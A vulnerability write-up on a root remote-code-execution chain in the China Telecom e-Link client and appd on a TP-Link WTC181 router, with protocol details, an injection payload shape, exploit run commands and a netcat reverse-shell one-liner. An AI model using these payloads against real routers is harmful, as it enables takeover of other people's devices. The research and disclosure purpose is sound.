# Root on the stock firmware: the e-Link gateway RCE

Authorized security research on the owner's own TP-Link WTC181 V2 (China Telecom build).
The result is unauthenticated remote code execution as root for whoever answers as the
router's WAN default gateway. In this project it gave the root shell that the flash dump
and the OpenWrt install started from.

Code: [exploit/elink_gateway.py](../exploit/elink_gateway.py),
[exploit/dhcpd.py](../exploit/dhcpd.py). Short usage notes:
[exploit/README.md](../exploit/README.md).

## Summary

The stock firmware runs `elinkclt`, China Telecom's e-Link client. At boot and about
every 15 seconds after that it opens a TCP connection to its WAN default gateway on port
32768 and takes commands from it. Two flaws chain into root:

1. **The gateway is not authenticated, and it can call any ubus method.** The session
   starts with a Diffie-Hellman exchange that provides encryption only. Nothing proves
   who the peer is. One of the commands the peer may then send is `ubus_call`, and its
   handler passes object and method names straight to ubus with no allowlist.
2. **`appd` puts a caller-supplied string into a shell command.** The ubus object
   `ctcapd.appd` has a method `install` with the arguments `appname` and `url`. It runs
   `wget --spider <url> 2>&1` through `popen`, as root, before it validates anything
   except the `http://` prefix. A `;` in `url` ends the `wget` command and starts the
   attacker's.

So a host that hands the router a DHCP lease with itself as the gateway gets a root
shell within one connection cycle.

| Item | Value |
|---|---|
| Device | TP-Link WTC181 V2, China Telecom OEM |
| Firmware | OpenWrt 12.09-rc1 fork ("Attitude Adjustment"), Linux 3.10.14, build 2021-06-25 |
| Vulnerable parts | `elinkclt` 1.0.4 (shipped as `/ipks/elinkclt_1.0.4.ipk`), `/bin/appd` |
| Position needed | the router's WAN default gateway |
| Authentication | none |
| Result | arbitrary commands as root |
| Stock shells | none over the network; `/bin/login` on the UART, vendor root password unknown |

The command strings are in the shipped `appd`: `wget --spider %s 2>&1` and
`wget %s -O %s 2>/var/ctc-wget.stderr`, next to `popen` and `system`.

## Why the gateway position is easy to get

The router's jacks carry no fixed roles. The stock firmware probes the ports with DHCP
discover, PADI and ARP and makes the port that answers its WAN
([hardware.md](hardware.md)). A computer that runs a DHCP server on a cable into the
router therefore becomes the WAN side, and its lease names the gateway. This was done
through one jack on this unit; the other jacks were not tried for the exploit.

In a real deployment the same position belongs to the upstream network: the ISP's
gateway, or anything that can answer DHCP on the WAN segment.

## The e-Link protocol

Recovered from the MIPS binary by static analysis.

Frame, both directions:

| Bytes | Field |
|---|---|
| 4 | magic `3f 72 1f b5` (constant 0xb51f723f) |
| 4 | body length, big-endian |
| N | body: JSON before the key exchange, AES-128-CBC of the JSON after it |

Every message is a JSON object with `type` and `sequence`.

Handshake, router as client:

1. Router sends `keyngreq` with `version` (`V2019.1.0`) and
   `keymodelist: [{"keymode": "dh"}]`.
2. Gateway answers `keyngack` with `keymode: "dh"`.
3. Router sends `dh` with `data: {dh_key, dh_p, dh_g}`. It generates the 128-bit prime
   and the generator 2 itself (`DH_generate_parameters_ex`, in `gen_client_dh_key`
   at 0x4210bc).
4. Gateway answers `dh` with `data: {dh_p, dh_g, dh_key}`: the router's `dh_p` and
   `dh_g` echoed back and the gateway's public key.

The three values in step 4 sit directly under `data`. The handler at 0x411758 looks
them up there with `cJSON_GetObjectItem` and compares `dh_p` and `dh_g` with what it
sent. A reply that nests them one level deeper makes the handler return without an
answer, and the session then looks alive but nothing executes. That mistake cost the
most time in the whole chain.

Encryption after step 4:

- AES-128-CBC, IV of 16 zero bytes.
- Key = the raw 16-byte DH shared secret from `DH_compute_key`, no hashing
  (`gen_client_dh_aes_key` at 0x4212cc).
- No PKCS padding; the plaintext is zero-padded to 16 bytes.
- DH values travel as standard base64 of the big-endian number.
- The client rejects a shared secret shorter than 16 bytes ("aes key len invalid"). The
  gateway script therefore draws private keys until the secret has a non-zero top byte.

After the handshake the router sends `dev_reg`, and the gateway may send any type from
the dispatch table.

## The `ubus_call` message

Handler at 0x408920. Two forms work.

Flat, used by the script: `data` is not an array, and object and method are at the top
level. The handler takes the branch at 0x408bd8 and passes `data` as the ubus arguments.

```json
{
  "type": "ubus_call",
  "sequence": 1001,
  "mac": "00:00:00:00:00:00",
  "object": "ctcapd.appd",
  "method": "install",
  "data": {"appname": "x", "url": "http://127.0.0.1/a;<cmd>;#"}
}
```

Array: `data` is an array of `{object, method, message}` records; the loop at 0x408a78
invokes each one.

Checks made: `sequence` is a number, `mac` is a string, `object` and `method` are
strings. The content of `mac` is not checked. The call goes through `elink_ubus_call`
(0x4086b0), which resolves the object with `ctcap_get_objid_by_name` and calls
`ubus_invoke` with a 20-second timeout.

The router answers with `ubus_result` (`errcode`, `errmsg`, `object`, `method`, `data`).
For this exploit the answer is `errcode=10004`, "ubus_invoke failed: Unknown error: -1":
`install` returns -1 because the `wget` to the bogus URL fails. The injected command has
run by then.

## The injection in `appd`

`install` handler at 0x4034c8:

1. Parse the arguments. `url` must be present ("invalid argument", "invalid url").
2. `url` must start with `http://` or `https://`.
3. Call the wget runner at 0x405014. It formats `wget --spider %s 2>&1` and runs it
   with `popen` (wrapper at 0x401d20).
4. Only then look at `appname`.

The payload shape is

    http://127.0.0.1/a;<command>;#

The `;` ends the `wget` command, `<command>` runs as root, and `#` turns the rest of the
line (` 2>&1`) into a comment.

Practical points:

- The string passes through `/bin/sh` twice over, so quote with care. Single quotes
  around anything with `$` or `|`.
- The `--spider` call and the later download call can both run the injected command.
  Make payloads idempotent or guard them with a lock file.
- busybox `nc` on this build has no `-e`. A reverse shell needs a fifo:
  `mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | busybox nc HOST PORT > /tmp/f`.

## Running it

Wire the computer to a router jack. The examples use 192.168.50.1 for the computer and
lease 192.168.50.2 to the router.

```bash
pip3 install pycryptodome
sudo ifconfig <iface> alias 192.168.50.1 255.255.255.0
sudo python3 exploit/dhcpd.py <router-MAC> &
nc -lv 4444 &
sudo python3 exploit/elink_gateway.py -l 0.0.0.0 --lhost 192.168.50.1 --lport 4444
```

`dhcpd.py` answers only the given MAC and its two neighbours, so other devices on the
link are left alone. On macOS it sends from a second socket bound to the interface
address; otherwise the broadcast reply leaves through the default route.

The router connects within about 15 seconds. One message is sent per connection, then
the router closes it.

Proof without a shell: run a web server on the computer and let the router fetch from
it.

```bash
python3 -m http.server 8000 --bind 192.168.50.1 &
sudo python3 exploit/elink_gateway.py -l 0.0.0.0 \
    --url 'http://127.0.0.1/a;wget http://192.168.50.1:8000/EXEC_OK;#'
```

`GET /EXEC_OK` arrives twice per connection.

Without `--lhost` or `--url` the script writes `id` and `uname -a` to `/tmp/pwned` on
the router.

## What it was used for here

- **A persistent root login.** The stock overlay is a UBIFS (`ubi0_0` on `/overlay`),
  so a changed `/etc/passwd` survives reboots. From the reverse shell the root entry
  was replaced with a known md5crypt hash made by `openssl passwd -1`; the UART login
  then accepts that password. The firmware has no telnetd or dropbear, so the UART is
  the only interactive login.
- **The full flash dump.** `tools/stock_dump.py` starts the gateway with a reverse-shell
  payload guarded by a lock file, runs commands through the shell with markers, pulls
  each mtd device through `busybox nc` and compares it with `md5sum` on the router.
- **Rebooting on demand.** `tools/ramboot.py --reboot-via-elink` sends
  `http://127.0.0.1/a;reboot;#`. A warm reboot is the moment `factory_boot` can be
  stopped ([boot-chain.md](boot-chain.md)).
- **Testing the UART wiring** against serial counters on the router
  (`tools/uart_rxtest.py`).

## Paths that did not work

- **Cracking the vendor root hash.** md5crypt; rockyou with rules, masks up to
  `?a` x5, `?d` x10, `?l` x7 and custom wordlists found nothing.
- **Interrupting the bootloaders by key or button.** The first bootloader waits 300 ms
  and the second 0 ms, and both only accept a stop string. Neither reads the reset
  button, whatever the banner says. The stop string `slp` was found later, in the
  disassembly.
- **Firmware upgrade.** `dms` checks an RSA signature over the whole image.
- **Plugin install through the web API.** `install_plugin` needs a `plugin_id` from a
  table that only TLS-verified cloud replies fill.
- **Calling `ctcapd.appd` from the LAN.** The object is only reachable through daemons
  on the device.
- **Injection through configuration values** (SSIDs, DDNS, e-Link settings). None
  reached a shell.

## Reverse-engineering anchors

`elinkclt` 1.0.4:

| Address | What |
|---|---|
| 0x43bd34 | message dispatch table, 40 entries |
| 0x408920 | `ubus_call` handler; array loop 0x408a78, flat branch 0x408bd8 |
| 0x4086b0 | `elink_ubus_call` |
| 0x4274e0 | PLT entry of `ctcap_get_objid_by_name` |
| 0x411758 | `dh` handler |
| 0x411c08 | `keyngack` handler |
| 0x4207a4 | AES-CBC worker |
| 0x406d6c | framer |
| 0x406eb0 | send path (`cJSON_PrintUnformatted`, `ustream_write`) |
| 0x406c68 | message builder, adds `type` and the running `sequence` |

The dispatch table also holds, among others: `cfg`, `get_status`, `control`,
`ubus_subscribe`, `reboot`, `reset`, `save`, `wifi`, `ledswitch`, `wifiswitch`,
`wpsswitch`, `channelscan`, `real_devinfo`.

`appd`:

| Address | What |
|---|---|
| 0x4034c8 | `install` handler |
| 0x405014 | wget runner |
| 0x401d20 | `snprintf` + `popen` wrapper |

## Scope

- The attacker must be the router's WAN gateway. That means the upstream network or
  physical access to a jack. It is not reachable from the LAN side of a router whose
  WAN is already up elsewhere.
- No account or prior access is needed, and the result is root, because `appd` runs as
  root.
- This is the China Telecom software stack on a TP-Link board, not TP-Link's retail
  firmware. Other China Telecom OEM routers that ship the same `elinkclt` and `appd`
  may behave the same way; none was tested.
- OpenWrt does not contain `elinkclt` or `appd`. The stock image_1 kept as a fallback
  still does, whenever it is booted.
